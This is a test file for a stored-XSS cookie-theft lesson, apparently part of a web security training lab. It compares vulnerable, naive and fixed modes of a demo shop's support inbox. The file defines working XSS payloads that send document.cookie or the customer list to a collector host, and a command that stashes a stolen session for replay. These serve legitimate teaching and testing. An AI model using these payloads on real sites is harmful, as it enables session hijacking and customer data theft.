import { beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { ORIGINS, clearCollector, collectorLog, demoFences, getPage, inAttacker, postForm, presenterApi, readTrace, replayUseCookie, resetXssRows } from "./helpers.ts";

const variant = "xss-cookie-theft";
const base = (mode: string) => `${ORIGINS.shop}/v/${variant}/${mode}`;
const collector = new URL(ORIGINS.collector).host;
const COOKIE_PAYLOAD = `<img src=x onerror="new Image().src='//${collector}/c?'+document.cookie">`;
// Naive's exfiltration: the customers' names (the local parts) in the path of one /oob/naive/ request, so
// they show on the collector's Callbacks page in the Victim pane.
const FETCH_PAYLOAD = `<img src=x onerror="fetch('customers').then(r=>r.text()).then(t=>navigator.sendBeacon('//${collector}/oob/naive/'+t.match(/[\\w.]+(?=@nordvik)/g).join(',')))">`;
const CUSTOMER_LIST = /POST \/oob\/naive\/admin,erik\.lund,anna\.berg[\w.,]* from=/;
const STOLEN = /GET \/c\?nordvik_session=([0-9a-f]{64})/;

beforeEach(async () => {
  await resetXssRows();
  await clearCollector();
});

const post = (mode: string, message: string) => postForm(`${base(mode)}/support`, { topic: "Order", order: "", message });
const adminLogin = (mode: string) => postForm(`${base(mode)}/login`, { customer: "admin", secret: "nordvik-admin-demo-only" }); // secret-scan:allow
const adminCookie = async (mode: string) => (await adminLogin(mode)).setCookies[0]!.split(";")[0]!;
/** Has the bot (the shop's admin) open the Support inbox, as the lesson's first victim-bot fence does. */
async function botReadsInbox(mode: string): Promise<void> {
  const r = await presenterApi("/api/victim/run", { variant, mode, step: 2, index: 0 });
  assert.equal(r.status, 200, r.text);
  const result = JSON.parse(r.text) as { ok: boolean; log: string[] };
  assert.equal(result.ok, true, r.text);
  assert.ok(result.log.includes(`opened admin/support → 200`), r.text);
}
const waitFor = async (re: RegExp, ms = 5000): Promise<RegExpMatchArray> => {
  const deadline = Date.now() + ms;
  for (;;) {
    const m = (await collectorLog()).match(re);
    if (m) return m;
    if (Date.now() > deadline) throw new Error(`the collector never logged ${re}:\n${await collectorLog()}`);
    await new Promise((r) => setTimeout(r, 250));
  }
};

test("every mode: anyone can write to support, and only the admin sees the inbox", async () => {
  for (const mode of ["vulnerable", "naive", "fixed"]) {
    const form = await getPage(`${base(mode)}/support`);
    assert.equal(form.status, 200, mode);
    assert.match(form.text, /<h1>Contact support<\/h1>/, mode);
    const sent = await post(mode, `Hello from ${mode}`);
    assert.equal(sent.status, 200, mode);
    assert.match(sent.text, /Thanks, we have your message/, mode);
    for (const bad of ["", "x".repeat(2001)]) assert.equal((await post(mode, bad)).status, 400, `${mode}: ${bad.length} characters`);
    assert.equal((await post(mode, "x".repeat(2000))).status, 200, `${mode}: 2000 characters`);
    assert.equal((await getPage(`${base(mode)}/admin/support`)).status, 303, `${mode}: signed out`);
    assert.equal((await getPage(`${base(mode)}/admin/support`)).location, `/v/${variant}/${mode}/login`, mode);
    const customer = (await postForm(`${base(mode)}/login`, { customer: "erik.lund", secret: "lingonberry-2021" })).setCookies[0]!.split(";")[0]!; // secret-scan:allow
    const asCustomer = await getPage(`${base(mode)}/admin/support`, customer);
    assert.equal(asCustomer.status, 303, `${mode}: a customer`);
    assert.equal(asCustomer.location, `/v/${variant}/${mode}/login`, mode);
    const inbox = await getPage(`${base(mode)}/admin/support`, await adminCookie(mode));
    assert.equal(inbox.status, 200, mode);
    assert.match(inbox.text, /Hello from/, mode);
    assert.match(inbox.text, /Do you ship to Åland\?/, `${mode}: the seed's UTF-8 survives`);
    assert.equal((inbox.text.match(/<tr><td/g) ?? []).length, 5, `${mode}: the five latest messages`);
    assert.match(inbox.text, /href="\/v\/xss-cookie-theft\/[a-z]+\/admin\/support" aria-current="page">Support</, mode);
    await resetXssRows();
  }
  const event = await readTrace(variant, (e) => e["kind"] === "note" && String(e["detail"]).startsWith("support message: Hello from"));
  assert.ok(event);
});

test("vulnerable: the session cookie is readable by script", async () => {
  const r = await adminLogin("vulnerable");
  assert.match(r.setCookies[0] ?? "", /^nordvik_session=[0-9a-f]{64};/);
  assert.doesNotMatch(r.setCookies[0] ?? "", /HttpOnly/i);
});

test("naive and fixed: the session cookie is HttpOnly", async () => {
  for (const mode of ["naive", "fixed"]) assert.match((await adminLogin(mode)).setCookies[0] ?? "", /HttpOnly/i, mode);
});

test("vulnerable: the admin's browser sends its cookie to the collector, and the cookie opens the back office", { timeout: 60_000 }, async () => {
  assert.equal((await post("vulnerable", COOKIE_PAYLOAD)).status, 200);
  const inbox = await getPage(`${base("vulnerable")}/admin/support`, await adminCookie("vulnerable"));
  assert.ok(inbox.text.includes(`<td class="cell-clip">${COOKIE_PAYLOAD}</td>`), "the message comes back raw");
  await botReadsInbox("vulnerable");
  const m = await waitFor(STOLEN);
  const office = await getPage(`${base("vulnerable")}/admin`, `nordvik_session=${m[1]}`);
  assert.equal(office.status, 200);
  assert.match(office.text, /Welcome back, admin/);
});

test("naive: the same payload arrives empty, the fetch payload sends the customer list", { timeout: 90_000 }, async () => {
  assert.equal((await post("naive", COOKIE_PAYLOAD)).status, 200);
  await botReadsInbox("naive");
  // The script ran (the request arrived), but HttpOnly kept the cookie out of document.cookie.
  await waitFor(/GET \/c\?$/m);
  assert.doesNotMatch(await collectorLog(), /nordvik_session/);

  await resetXssRows();
  await clearCollector();
  assert.equal((await post("naive", FETCH_PAYLOAD)).status, 200);
  await botReadsInbox("naive");
  await waitFor(CUSTOMER_LIST);
});

test("fixed: the payloads show as text in the inbox and nothing reaches the collector", { timeout: 60_000 }, async () => {
  assert.equal((await post("fixed", COOKIE_PAYLOAD)).status, 200);
  assert.equal((await post("fixed", FETCH_PAYLOAD)).status, 200);
  const inbox = await getPage(`${base("fixed")}/admin/support`, await adminCookie("fixed"));
  assert.ok(inbox.text.includes("&lt;img src=x onerror="), "escaped");
  assert.ok(!inbox.text.includes("<img src=x"), "no raw markup");
  const csp = await fetch(`${base("fixed")}/admin/support`);
  assert.match(csp.headers.get("content-security-policy") ?? "", /script-src 'self'/);
  await csp.text();
  await botReadsInbox("fixed");
  await new Promise((r) => setTimeout(r, 3000));
  assert.doesNotMatch(await collectorLog(), /\/c|\/oob\/(vulnerable|naive|fixed)\//);
});

test("the bot's visit shows in the trace", { timeout: 60_000 }, async () => {
  assert.equal((await post("vulnerable", COOKIE_PAYLOAD)).status, 200);
  await botReadsInbox("vulnerable");
  const document = await readTrace(variant, (e) => e["kind"] === "browser" && /^admin's browser: GET http:\/\/127\.0\.0\.1:\d+\/v\/xss-cookie-theft\/vulnerable\/admin\/support → 200$/.test(String(e["detail"])));
  assert.equal(document["service"], "victim");
  const beacon = await readTrace(variant, (e) => e["kind"] === "browser" && /127\.0\.0\.1:8091\/c/.test(String(e["detail"])));
  assert.ok(beacon);
});

test("a payload that beacons for ever still lets the run finish", { timeout: 60_000 }, async () => {
  // Network idle never comes: the bot must cap that wait and still report its run.
  assert.equal((await post("vulnerable", `<img src=x onerror="setInterval(()=>navigator.sendBeacon('//${collector}/c','tick'),200)">`)).status, 200);
  await botReadsInbox("vulnerable");
  await waitFor(/POST \/c tick/);
});

const LESSON = "A03/xss/cookie-theft.md";
const STASH = (mode: string) => `grep -o 'nordvik_session=[0-9a-f]*' ~/collector.log | tail -1 | /opt/tools/use-cookie.py ${variant}/${mode}`;

test("the lesson's fences are the ones these tests replay", async () => {
  // One terminal step: the stash, the attacker's tool. The customer list lands on the Callbacks page.
  assert.deepEqual(await demoFences(LESSON), [STASH("vulnerable")]);
  assert.deepEqual(await demoFences(LESSON, "attacker-web"), [`phish/use-cookie-${variant}`, "loot/oob"]);
  assert.deepEqual(await demoFences(LESSON, "victim-bot"), Array(4).fill("admin-reads-support"));
});

test("vulnerable: the stolen cookie is replayed in the Victim pane and the back office greets the admin", { timeout: 90_000 }, async () => {
  const [victim] = await demoFences(LESSON, "victim");
  assert.equal(victim, COOKIE_PAYLOAD, "the first victim fence is the cookie payload");
  assert.equal((await post("vulnerable", victim)).status, 200);
  await botReadsInbox("vulnerable");
  await waitFor(STOLEN);
  const out = await inAttacker([STASH("vulnerable")]);
  assert.equal(out.code, 0, out.stderr);
  assert.match(out.stdout, /Stashed nordvik_session for xss-cookie-theft\/vulnerable/);
  const r = await replayUseCookie(variant, "vulnerable");
  assert.equal(r.status, 303);
  assert.match(r.setCookies[0]!, /^nordvik_session=[0-9a-f]{64}; Path=\/v\/xss-cookie-theft\/vulnerable\/; HttpOnly; SameSite=Lax$/);
  assert.equal(r.location, `${ORIGINS.shop}/v/${variant}/vulnerable/admin`);
  assert.equal(r.landing.status, 200);
  assert.match(r.landing.text, /Welcome back, admin/);
});

test("naive: HttpOnly leaves no cookie to hand over, and the vulnerable mode's session is no use here", { timeout: 90_000 }, async () => {
  assert.equal((await post("naive", COOKIE_PAYLOAD)).status, 200);
  await botReadsInbox("naive");
  await waitFor(/GET \/c\?$/m);
  const none = await inAttacker([STASH("naive")]);
  assert.notEqual(none.code, 0, "nothing in the log to stash");
  // The cookie the vulnerable mode lost does not open the naive back office: each mode has its own sessions.
  const stolen = (await adminCookie("vulnerable")).split("=")[1]!;
  assert.equal((await getPage(`${base("naive")}/admin`, `nordvik_session=${stolen}`)).status, 303);
  assert.equal((await post("naive", FETCH_PAYLOAD)).status, 200);
  await botReadsInbox("naive");
  await waitFor(CUSTOMER_LIST);
  // The lesson's last Naive step opens the Callbacks page: the shop's customer list, in its own row.
  const loot = await getPage(`${ORIGINS.collector}/loot/oob/naive`);
  assert.equal(loot.status, 200);
  assert.match(loot.text, /<td>\/oob\/naive\/admin,erik\.lund,anna\.berg[\w.,]*<\/td>/);
});

test("fixed: the same message reaches no collector and leaves no cookie to hand over", { timeout: 90_000 }, async () => {
  assert.equal((await post("fixed", COOKIE_PAYLOAD)).status, 200);
  await botReadsInbox("fixed");
  await new Promise((r) => setTimeout(r, 1500));
  assert.doesNotMatch(await collectorLog(), /GET \/c\?/);
  const none = await inAttacker([STASH("fixed")]);
  assert.notEqual(none.code, 0);
});

test("the lesson's victim fences are the two payloads, the cookie one three times", async () => {
  const fences = await demoFences(LESSON, "victim");
  assert.deepEqual(fences, [COOKIE_PAYLOAD, COOKIE_PAYLOAD, FETCH_PAYLOAD, COOKIE_PAYLOAD]);
});
